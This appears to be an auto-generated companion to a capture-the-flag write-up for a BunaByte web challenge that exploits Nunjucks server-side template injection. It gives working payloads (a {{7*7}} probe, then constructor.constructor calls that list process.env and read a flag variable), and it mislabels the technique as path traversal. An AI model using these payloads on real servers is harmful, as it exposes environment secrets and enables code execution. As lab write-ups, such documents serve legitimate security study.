# Recognition Roulette — SSTI

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-44EA9B08C8FEF568`
> Repository: Nate-br/ethiopian-ctf-writeups
> Original path: BunaByte/web/Recognition Roulette — SSTI.md
> Source: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/web/Recognition%20Roulette%20—%20SSTI.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** BunaByte
**Difficulty:** 

## Description

The portal has a simple form with employee_name and recognition_message fields that POST to /api/recognize. The server renders the HTML with user input directly into the response — confirming server-side template injection (SSTI) in Nunjucks, behind a blacklist that blocks block helpers.

## Concept

The portal has a simple form with employee_name and recognition_message fields that POST to /api/recognize. The server renders the HTML with user input directly into the response — confirming server-side template injection (SSTI) in Nunjucks, behind a blacklist that blocks block helpers.

## Objective

Reproduce the documented solution for Recognition Roulette — SSTI and recover the flag.

## Prerequisites

- List all environment variables: Found CTF_FLAG among the env vars. Extract it: Flag: [REDACTED]

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Confirming SSTI
- Reading Environment Variables

## Phases

### analysis: Confirming SSTI

Response: "Recognition for 49" — template injection confirmed in Nunjucks.

**Expected:** POST /api/recognize
Content-Type: application/json

{"employee_name":"{{7*7}}","recognition_message":"hello"}

### analysis: Reading Environment Variables

List all environment variables: Found CTF_FLAG among the env vars. Extract it: Flag: [REDACTED]

**Expected:** {{constructor.constructor("return JSON.stringify(Object.keys(globalThis.process.env))")()}}
...
{{constructor.constructor("return globalThis.process.env.CTF_FLAG")()}}

## Lessons Learned

- Vulnerability: Server-Side Template Injection (SSTI) in Nunjucks.
- Filter bypass: block helpers ({% %}) were blacklisted, but simple expressions ({{}}) were not.
- Prototype chain: used constructor.constructor to reach the Function constructor from the template context.
- Data exfiltration: read globalThis.process.env.CTF_FLAG via a dynamically created Function.
- The same {{7*7}} payload stored as literal text on the main platform's profile fields — see [[BunaByte Vulnerability Assessment]] — showing that the filter (or lack of a template engine) is what makes a lab exploitable.

## Source

- Repository: `Nate-br/ethiopian-ctf-writeups`
- Path: `BunaByte/web/Recognition Roulette — SSTI.md`
- Commit: `d4d7fb1eb4726f6088db6b8db57db8802e6d1712`
- URL: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/web/Recognition%20Roulette%20—%20SSTI.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
